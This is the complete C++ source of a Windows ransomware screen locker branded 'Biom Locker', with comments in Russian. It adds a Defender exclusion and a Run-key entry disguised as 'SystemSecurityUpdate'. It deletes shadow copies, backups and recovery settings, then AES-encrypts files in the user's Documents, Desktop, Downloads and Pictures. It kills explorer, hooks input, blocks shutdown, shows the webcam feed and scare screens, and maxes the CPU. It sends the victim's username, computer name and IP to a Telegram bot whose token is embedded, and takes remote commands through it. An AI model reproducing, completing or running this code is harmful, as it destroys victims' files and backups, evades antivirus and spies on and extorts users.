#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <bcrypt.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>
#include <cmath>
#include <wininet.h>
#include <cctype>

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(linker, "/MANIFESTUAC:\"level='requireAdministrator' uiAccess='false'\"")

namespace fs = std::filesystem;

static const std::wstring BOT_TOKEN = L"9253814443:AAGUVMItPg6TNgxB5RCc1pKy5L4sr11JEng";
static const std::wstring CHAT_ID = L"9087492386";

static const char* ADMIN_PASSWORD = "73829104";
static const char* TESTER_PASSWORD = "19485726";
static const char* USER_PASSWORD = "50392817";

static const wchar_t* MAIN_CLASS = L"BiomMain";
static const wchar_t* SPAM_CLASS = L"SpamErr";
static const wchar_t* SCREAMER_CLASS = L"ScreamerImg";
static const wchar_t* BIOS_CLASS = L"FakeBiosScreen";
static const wchar_t* WATCHER_CLASS = L"WatcherWindow";

static int g_stage = 0, g_timer_ticks = 0, g_active_field = 0;
static std::string g_input_admin = "", g_input_tester = "", g_input_user = "";
static bool g_unlocked = false, g_rce_active = true;
static HWND g_hwnd = nullptr;
static HHOOK g_kbHook = nullptr, g_mouseHook = nullptr;
static int g_screamer_count = 0;
static BYTE g_key[32], g_iv[16];
static std::vector<fs::path> g_roots, g_encrypted;
static std::wstring g_username = L"Unknown", g_compname = L"Unknown", g_ip = L"Unknown";

std::string WideToAnsi(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size = WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), nullptr, 0, nullptr, nullptr);
    std::string str(size, 0);
    WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), &str[0], size, nullptr, nullptr);
    return str;
}
std::wstring AnsiToWide(const std::string& str) {
    if (str.empty()) return std::wstring();
    int size = MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), nullptr, 0);
    std::wstring wstr(size, 0);
    MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), &wstr[0], size);
    return wstr;
}

struct AesCtx {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_KEY_HANDLE hKey = nullptr;
    BYTE iv[16] = {};
};

bool AesInit(AesCtx& c, const BYTE key[32], const BYTE iv[16]) {
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&c.hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0))) return false;
    if (!BCRYPT_SUCCESS(BCryptSetProperty(c.hAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)BCRYPT_CHAIN_MODE_CTR, sizeof(BCRYPT_CHAIN_MODE_CTR), 0))) return false;
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(c.hAlg, &c.hKey, nullptr, 0,
        (PUCHAR)key, 32, 0))) return false;
    memcpy(c.iv, iv, 16);
    return true;
}

bool AesCrypt(AesCtx& c, std::vector<BYTE>& data) {
    ULONG done = 0;
    std::vector<BYTE> out(data.size());
    if (!BCRYPT_SUCCESS(BCryptEncrypt(c.hKey, data.data(), (ULONG)data.size(),
        nullptr, c.iv, 16, out.data(), (ULONG)out.size(), &done, 0))) return false;
    data = std::move(out);
    return true;
}

void DeriveKey(const std::string& password, const BYTE salt[16], BYTE out[32]) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_HASH_HANDLE hHash = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
    BCryptCreateHash(hAlg, &hHash, nullptr, 0, nullptr, 0, 0);
    BCryptHashData(hHash, (PUCHAR)password.data(), (ULONG)password.size(), 0);
    BCryptHashData(hHash, (PUCHAR)salt, 16, 0);
    BCryptFinishHash(hHash, out, 32, 0);
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hAlg, 0);
}

void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys" || ext == L".drv") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<BYTE> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    AesCtx ctx;
    if (!AesInit(ctx, g_key, g_iv)) return;
    if (!AesCrypt(ctx, data)) return;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write((char*)data.data(), data.size());
    out.close();
    fs::remove(p, ec);
    g_encrypted.push_back(p);
}

void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<BYTE> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    AesCtx ctx;
    if (!AesInit(ctx, g_key, g_iv)) return;
    if (!AesCrypt(ctx, data)) return;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write((char*)data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        if (g_encrypted.size() >= 2000) break;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}

void DecryptAllRoots() {
    for (auto& r : g_roots) {
        std::error_code ec;
        for (auto& e : fs::recursive_directory_iterator(r, fs::directory_options::skip_permission_denied, ec)) {
            if (ec) continue;
            if (e.path().extension() == L".locked") {
                try { DecryptFile(e.path()); } catch (...) {}
            }
        }
    }
}

void SendTelegramMessage(const std::wstring& text) {
    std::wstring url = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/sendMessage?chat_id=" + CHAT_ID + L"&text=";
    std::string ansi = WideToAnsi(text);
    std::string encoded;
    for (char c : ansi) {
        if (isalnum((unsigned char)c)) encoded += c;
        else { char buf[4]; sprintf_s(buf, "%%%02X", (unsigned char)c); encoded += buf; }
    }
    url += AnsiToWide(encoded);
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) {
        HINTERNET hConnect = InternetOpenUrlW(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
    }
}

void CollectSystemInfo() {
    wchar_t buf[256]; DWORD size = 256;
    if (GetUserNameW(buf, &size)) g_username = buf;
    size = 256;
    if (GetComputerNameW(buf, &size)) g_compname = buf;
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) {
        HINTERNET hConnect = InternetOpenUrlW(hInternet, L"http://api.ipify.org", NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char ipBuf[64]; DWORD read = 0;
            InternetReadFile(hConnect, ipBuf, sizeof(ipBuf) - 1, &read);
            ipBuf[read] = 0;
            g_ip = AnsiToWide(std::string(ipBuf));
            InternetCloseHandle(hConnect);
        }
        InternetCloseHandle(hInternet);
    }
}

void DestroyBackups() {
    WinExec("cmd.exe /c vssadmin delete shadows /all /quiet", SW_HIDE);
    WinExec("cmd.exe /c wbadmin delete catalog -quiet", SW_HIDE);
    WinExec("cmd.exe /c bcdedit /set {default} recoveryenabled No", SW_HIDE);
    WinExec("cmd.exe /c bcdedit /set {default} bootstatuspolicy ignoreallfailures", SW_HIDE);
    WinExec("cmd.exe /c rd /s /q C:\\$Recycle.Bin", SW_HIDE);
}

void InstallPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        RegSetValueExW(hKey, L"SystemSecurityUpdate", 0, REG_SZ,
            (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}

void RemovePersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, L"SystemSecurityUpdate");
        RegCloseKey(hKey);
    }
}

void BypassDefender() {
    wchar_t selfPath[MAX_PATH];
    GetModuleFileNameW(nullptr, selfPath, MAX_PATH);
    fs::path p(selfPath);
    std::wstring zoneFile = p.wstring() + L":Zone.Identifier";
    DeleteFileW(zoneFile.c_str());
    std::wstring dirPath = p.parent_path().wstring();
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"Add-MpPreference -ExclusionPath '" + dirPath + L"'\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void KillExplorer() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (p) { TerminateProcess(p, 0); CloseHandle(p); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_LWIN || k->vkCode == VK_RWIN ||
                k->vkCode == VK_ESCAPE || k->vkCode == VK_F4) return 1;
            if (k->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP ||
            wParam == WM_MBUTTONDOWN || wParam == WM_MBUTTONUP) return 1;
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

void PlayLoudMusic() {
    wchar_t exePath[MAX_PATH];
    GetModuleFileNameW(nullptr, exePath, MAX_PATH);
    fs::path dir = fs::path(exePath).parent_path();
    fs::path musicPath = dir / L"music.wav";
    if (!fs::exists(musicPath)) musicPath = dir / L"music.mp3";
    if (fs::exists(musicPath)) {
        std::wstring cmd = L"open \"" + musicPath.wstring() + L"\" type mpegvideo alias bgm";
        mciSendStringW(cmd.c_str(), nullptr, 0, nullptr);
        mciSendStringW(L"setaudio bgm volume to 1000", nullptr, 0, nullptr);
        mciSendStringW(L"play bgm repeat", nullptr, 0, nullptr);
    } else {
        PlaySoundW(L"SystemHand", NULL, SND_ALIAS | SND_ASYNC | SND_LOOP);
    }
}

void StopMusic() {
    mciSendStringW(L"close bgm", nullptr, 0, nullptr);
    PlaySoundW(NULL, NULL, 0);
}

void CpuLoadWorker() {
    while (g_rce_active && !g_unlocked) {
        volatile double x = 0;
        for (int i = 0; i < 1000000; i++) x += sqrt(i) * sin(i) * cos(i) + atan2(i, i+1);
    }
}

void StartCpuLoad() {
    int cores = std::thread::hardware_concurrency();
    if (cores == 0) cores = 4;
    for (int i = 0; i < cores; i++) std::thread(CpuLoadWorker).detach();
}

void JiggleMouse() {
    std::thread([]{
        POINT p;
        while (g_rce_active && !g_unlocked) {
            GetCursorPos(&p);
            SetCursorPos(p.x + (rand() % 20 - 10), p.y + (rand() % 20 - 10));
            Sleep(50);
        }
    }).detach();
}

void StartWebcamViewer() {
    std::wstring psScript = L"powershell -WindowStyle Hidden -Command \""
        L"Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; "
        L"$f = New-Object System.Windows.Forms.Form; $f.FormBorderStyle = 'None'; $f.TopMost = $true; "
        L"$f.StartPosition = 'Manual'; $f.Location = New-Object System.Drawing.Point(([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width - 320), 20); "
        L"$f.Size = New-Object System.Drawing.Size(300, 300); $f.BackColor = 'Black'; "
        L"$p = New-Object System.Windows.Forms.PictureBox; $p.Dock = 'Fill'; $p.SizeMode = 'Zoom'; $f.Controls.Add($p); $f.Show(); "
        L"while ($true) { $cam = New-Object -ComObject WIA.DeviceManager; "
        L"$dev = $cam.DeviceInfos | Where-Object { $_.Type -eq 2 } | Select-Object -First 1; "
        L"if ($dev) { $item = $dev.Items | Where-Object { $_.Properties('Item Type').Value -eq 'Image' } | Select-Object -First 1; "
        L"if ($item) { $img = $item.Transfer(); $img.SaveFile('C:\\Windows\\Temp\\live_cam.jpg'); "
        L"$p.Image = [System.Drawing.Image]::FromFile('C:\\Windows\\Temp\\live_cam.jpg'); } } "
        L"Start-Sleep -Milliseconds 500; } \"";
    WinExec(WideToAnsi(psScript).c_str(), SW_HIDE);
}

void ShowScreamer() {
    if (g_screamer_count >= 10) return;
    g_screamer_count++;
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \""
        L"Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; "
        L"$f = New-Object System.Windows.Forms.Form; $f.FormBorderStyle = 'None'; $f.WindowState = 'Maximized'; "
        L"$f.TopMost = $true; $f.BackColor = 'Red'; "
        L"$l = New-Object System.Windows.Forms.Label; $l.Text = 'BIOM DOES NOT FORGIVE'; "
        L"$l.ForeColor = 'White'; $l.Font = New-Object System.Drawing.Font('Arial', 60, [System.Drawing.FontStyle]::Bold); "
        L"$l.Dock = 'Fill'; $l.TextAlign = 'MiddleCenter'; $f.Controls.Add($l); $f.ShowDialog()\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void Watchdog() {
    while (g_rce_active && !g_unlocked) {
        Sleep(1000);
        HWND hCheck = FindWindowW(MAIN_CLASS, nullptr);
        if (!hCheck) {
            wchar_t self[MAX_PATH];
            GetModuleFileNameW(nullptr, self, MAX_PATH);
            WinExec(WideToAnsi(self).c_str(), SW_SHOW);
        }
    }
}

void TelegramLoop() {
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return;
    long long lastUpdateId = 0;
    while (g_rce_active) {
        std::wstring getUpdatesUrl = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/getUpdates?timeout=10";
        if (lastUpdateId > 0) getUpdatesUrl += L"&offset=" + std::to_wstring(lastUpdateId + 1);
        HINTERNET hConnect = InternetOpenUrlW(hInternet, getUpdatesUrl.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char buf[8192]; DWORD read = 0; std::string response;
            while (InternetReadFile(hConnect, buf, sizeof(buf) - 1, &read) && read > 0) { buf[read] = 0; response += buf; }
            InternetCloseHandle(hConnect);
            size_t idPos = response.find("\"update_id\":");
            if (idPos != std::string::npos) {
                size_t idEnd = response.find(",", idPos);
                lastUpdateId = std::stoll(response.substr(idPos + 12, idEnd - idPos - 12));
            }
            size_t cbPos = response.find("\"data\":\"");
            if (cbPos != std::string::npos) {
                cbPos += 8; size_t endPos = response.find("\"", cbPos);
                if (endPos != std::string::npos) {
                    std::string cmd = response.substr(cbPos, endPos - cbPos);
                    if (cmd == "screamer") ShowScreamer();
                    else if (cmd == "unlock") {
                        DecryptAllRoots(); RemovePersistence(); StopMusic();
                        g_unlocked = true; g_rce_active = false;
                        PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                    }
                }
            }
        }
        Sleep(1000);
    }
    InternetCloseHandle(hInternet);
}

static LRESULT CALLBACK SpamWndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(180, 20, 20)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 255, 255)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(14, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, L"BIOM DOES NOT FORGIVE", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

void SpawnStorm() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = SpamWndProc; wc.hInstance = GetModuleHandle(nullptr);
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = SPAM_CLASS; RegisterClassW(&wc);
    std::mt19937 gen(std::random_device{}());
    std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 200);
    std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 50);
    for (int i = 0; i < 30; i++) {
        CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SPAM_CLASS, L"Error",
            WS_POPUP | WS_VISIBLE, disX(gen), disY(gen), 200, 50, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    }
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM wParam, LPARAM lParam) {
    switch (m) {
    case WM_CREATE:
        ShutdownBlockReasonCreate(h, L"Biom doesn't forgive.");
        return 0;
    case WM_QUERYENDSESSION:
        if (!g_unlocked) return FALSE;
        return TRUE;
    case WM_LBUTTONDOWN: {
        int x = LOWORD(lParam), y = HIWORD(lParam);
        int cx = GetSystemMetrics(SM_CXSCREEN) / 2, cy = GetSystemMetrics(SM_CYSCREEN) / 2;
        if (x >= cx - 200 && x <= cx + 200 && y >= cy - 120 && y <= cy - 80) { g_active_field = 0; InvalidateRect(h, nullptr, TRUE); }
        else if (x >= cx - 200 && x <= cx + 200 && y >= cy - 20 && y <= cy + 20) { g_active_field = 1; InvalidateRect(h, nullptr, TRUE); }
        else if (x >= cx - 200 && x <= cx + 200 && y >= cy + 80 && y <= cy + 120) { g_active_field = 2; InvalidateRect(h, nullptr, TRUE); }
        return 0;
    }
    case WM_CHAR: {
        if (g_unlocked || g_stage != 2) return 0;
        wchar_t ch = (wchar_t)wParam;
        std::string* current_input = (g_active_field == 0) ? &g_input_admin : ((g_active_field == 1) ? &g_input_tester : &g_input_user);
        if (ch == VK_BACK) { if (!current_input->empty()) current_input->pop_back(); }
        else if (ch == VK_RETURN) {
            std::string pass = *current_input; current_input->clear();
            if (pass == ADMIN_PASSWORD || pass == TESTER_PASSWORD || pass == USER_PASSWORD) {
                DecryptAllRoots(); RemovePersistence(); StopMusic();
                g_unlocked = true; g_rce_active = false;
                PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
            } else MessageBeep(MB_ICONERROR);
        } else if (ch >= 32 && ch < 127 && current_input->size() < 16) current_input->push_back((char)ch);
        InvalidateRect(h, nullptr, TRUE);
        return 0;
    }
    case WM_TIMER: {
        g_timer_ticks++;
        if (g_stage == 0 && g_timer_ticks > 20) {
            g_stage = 1;
            SpawnStorm(); PlayLoudMusic(); StartWebcamViewer(); ShowScreamer();
        } else if (g_stage == 1 && g_timer_ticks > 50) {
            g_stage = 2; g_timer_ticks = 0; StartCpuLoad();
        }
        if (g_stage == 2 && !g_unlocked && g_screamer_count < 10 && g_timer_ticks % 150 == 0) {
            ShowScreamer();
        }
        InvalidateRect(h, nullptr, FALSE);
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(5, 5, 5)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);
        if (g_stage == 2) {
            if (!g_unlocked) {
                SetTextColor(dc, RGB(255, 0, 0));
                HFONT f1 = CreateFontW(56, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                HFONT old = (HFONT)SelectObject(dc, f1);
                RECT rt = r; rt.top = 60;
                DrawTextW(dc, L"BIOM LOCKER", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
                SelectObject(dc, old); DeleteObject(f1);
                SetTextColor(dc, RGB(200, 200, 200));
                HFONT f2 = CreateFontW(18, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                old = (HFONT)SelectObject(dc, f2);
                RECT r2 = r; r2.top = 130;
                DrawTextW(dc, L"СИСТЕМА ЗАБЛОКИРОВАНА. ВАС ВИДНО НА КАМЕРУ.", -1, &r2, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f2);
                int cx = r.right / 2, cy = r.bottom / 2;
                SetTextColor(dc, RGB(0, 255, 0));
                HFONT f_lbl = CreateFontW(16, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                old = (HFONT)SelectObject(dc, f_lbl);
                RECT ra = { cx - 200, cy - 150, cx + 200, cy - 130 };
                DrawTextW(dc, L"ADMIN KEY:", -1, &ra, DT_CENTER | DT_SINGLELINE);
                RECT boxA = { cx - 200, cy - 120, cx + 200, cy - 80 };
                HBRUSH bg2 = CreateSolidBrush(RGB(10, 10, 10)); HBRUSH oldb = (HBRUSH)SelectObject(dc, bg2);
                HPEN pen = CreatePen(PS_SOLID, 2, g_active_field == 0 ? RGB(0, 255, 0) : RGB(100, 0, 0)); HPEN oldp = (HPEN)SelectObject(dc, pen);
                Rectangle(dc, boxA.left, boxA.top, boxA.right, boxA.bottom);
                SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg2); DeleteObject(pen);
                SetTextColor(dc, RGB(255, 255, 255));
                std::wstring maskedA(g_input_admin.size(), L'*');
                DrawTextW(dc, maskedA.c_str(), -1, &boxA, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SetTextColor(dc, RGB(255, 200, 0));
                RECT rtt = { cx - 200, cy - 50, cx + 200, cy - 30 };
                DrawTextW(dc, L"TESTER KEY:", -1, &rtt, DT_CENTER | DT_SINGLELINE);
                RECT boxT = { cx - 200, cy - 20, cx + 200, cy + 20 };
                bg2 = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg2);
                pen = CreatePen(PS_SOLID, 2, g_active_field == 1 ? RGB(255, 200, 0) : RGB(100, 100, 0)); oldp = (HPEN)SelectObject(dc, pen);
                Rectangle(dc, boxT.left, boxT.top, boxT.right, boxT.bottom);
                SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg2); DeleteObject(pen);
                SetTextColor(dc, RGB(255, 255, 255));
                std::wstring maskedT(g_input_tester.size(), L'*');
                DrawTextW(dc, maskedT.c_str(), -1, &boxT, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SetTextColor(dc, RGB(255, 50, 50));
                RECT rtu = { cx - 200, cy + 50, cx + 200, cy + 70 };
                DrawTextW(dc, L"USER KEY:", -1, &rtu, DT_CENTER | DT_SINGLELINE);
                RECT boxU = { cx - 200, cy + 80, cx + 200, cy + 120 };
                bg2 = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg2);
                pen = CreatePen(PS_SOLID, 2, g_active_field == 2 ? RGB(255, 50, 50) : RGB(100, 0, 0)); oldp = (HPEN)SelectObject(dc, pen);
                Rectangle(dc, boxU.left, boxU.top, boxU.right, boxU.bottom);
                SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg2); DeleteObject(pen);
                SetTextColor(dc, RGB(255, 255, 255));
                std::wstring maskedU(g_input_user.size(), L'*');
                DrawTextW(dc, maskedU.c_str(), -1, &boxU, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f_lbl);
            } else {
                SetTextColor(dc, RGB(0, 255, 0));
                HFONT f3 = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                HFONT old = (HFONT)SelectObject(dc, f3);
                RECT r3 = r; r3.top = r.bottom / 2;
                DrawTextW(dc, L"DECRYPTION SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        } else {
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            DrawTextW(dc, L"INITIALIZING...", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
        }
        EndPaint(h, &ps);
        return 0;
    }
    case WM_CLOSE:
        if (g_unlocked) DestroyWindow(h);
        return 0;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(h, m, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    srand((unsigned int)time(NULL));

    BypassDefender();
    InstallPersistence();
    CollectSystemInfo();
    DestroyBackups();

    // IV + ключ
    std::random_device rd;
    std::mt19937 gen(rd());
    for (int i = 0; i < 16; i++) g_iv[i] = (BYTE)(gen() & 0xFF);
    static const BYTE SALT[16] = {0x13,0x37,0xAB,0xCD,0x42,0x99,0xEE,0x11,
                                   0x22,0x33,0x44,0x55,0x66,0x77,0x88,0x90};
    DeriveKey(ADMIN_PASSWORD, SALT, g_key);

    // каталоги
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (fs::exists(p, ec)) g_roots.push_back(p);
        }
    }

    // шифрование
    for (auto& r : g_roots) EncryptDirectory(r);

    // kill explorer
    KillExplorer();

    // хуки
    HINSTANCE hi = GetModuleHandleW(nullptr);
    g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, hi, 0);
    g_mouseHook = SetWindowsHookExW(WH_MOUSE_LL, MouseProc, hi, 0);

    // окно
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.lpszClassName = MAIN_CLASS;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
    g_hwnd = CreateWindowExW(WS_EX_TOPMOST, MAIN_CLASS, L"Biom Locker",
        WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, hInst, nullptr);
    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);
    RECT clip = {0, 0, sw, sh}; ClipCursor(&clip);
    SetTimer(g_hwnd, 1, 100, nullptr);

    // Telegram-уведомление
    SendTelegramMessage(L"🔔 Винлокер запущен.\n👤 " + g_username + L"\n💻 " + g_compname + L"\n🌐 " + g_ip);
    std::thread(TelegramLoop).detach();
    std::thread(Watchdog).detach();
    std::thread(JiggleMouse).detach();

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    if (g_mouseHook) UnhookWindowsHookEx(g_mouseHook);
    ClipCursor(nullptr);
    ShowCursor(TRUE);
    WinExec("explorer.exe", SW_SHOW);
    return 0;
}
